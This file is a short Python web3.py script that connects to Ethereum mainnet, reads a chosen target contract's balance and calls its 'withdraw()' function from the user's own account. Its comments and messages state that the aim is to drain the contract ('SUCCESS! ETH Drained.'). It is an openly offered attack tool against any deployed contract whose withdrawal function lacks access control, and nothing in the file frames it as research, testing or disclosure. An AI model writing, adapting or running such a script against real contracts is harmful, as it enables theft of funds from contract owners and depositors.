import os
from web3 import Web3
from dotenv import load_dotenv

# Load environment variables
load_dotenv()

# 1. CONFIGURATION
TARGET_CONTRACT_ADDRESS = os.getenv('TARGET_CONTRACT_ADDRESS', 'insert_here')
YOUR_PRIVATE_KEY = os.getenv('PRIVATE_KEY', 'insert_here')
YOUR_ADDRESS = os.getenv('YOUR_ADDRESS', 'insert_here')
RPC_URL = os.getenv('RPC_URL', 'https://mainnet.infura.io/v3/insert_here')

# 2. CONNECT TO ETHEREUM
if not YOUR_PRIVATE_KEY or YOUR_PRIVATE_KEY == 'insert_here':
    print("Please set YOUR_PRIVATE_KEY in .env or main.py")
    exit()

w3 = Web3(Web3.HTTPProvider(RPC_URL))
account = w3.eth.account.from_key(YOUR_PRIVATE_KEY)

# 3. DEFINE THE ABI
ABI = [
 {
 "constant": False,
 "inputs": [],
 "name": "withdraw",
 "outputs": [],
 "type": "function"
 }
]

# 4. CREATE CONTRACT INSTANCE
contract = w3.eth.contract(address=TARGET_CONTRACT_ADDRESS, abi=ABI)

print(f"Target: {TARGET_CONTRACT_ADDRESS}")

# 5. CHECK BALANCE BEFORE DRAINING
balance = w3.eth.get_balance(TARGET_CONTRACT_ADDRESS)
print(f"Contract Balance: {w3.from_wei(balance, 'ether')} ETH")

if balance == 0:
 print("No ETH to drain!")
 exit()

# 6. BUILD TRANSACTION
nonce = w3.eth.get_transaction_count(YOUR_ADDRESS)

tx = contract.functions.withdraw().build_transaction({
 'from': YOUR_ADDRESS,
 'nonce': nonce,
 'gasPrice': w3.to_wei('20', 'gwei'),
 'chainId': 1
})

estimated_gas = w3.eth.estimate_gas(tx)
tx['gas'] = int(estimated_gas * 1.1)

# 7. SIGN AND SEND TRANSACTION
try:
 signed_tx = account.sign_transaction(tx)
 tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
 
 print(f"Transaction Sent! Hash: {tx_hash.hex()}")
 print(f"Check Etherscan: https://etherscan.io/tx/{tx_hash.hex()}")
 
 receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
 if receipt['status'] == 1:
  print("SUCCESS! ETH Drained.")
 else:
  print("Transaction Failed.")
 
except Exception as e:
 print(f"Error: {e}")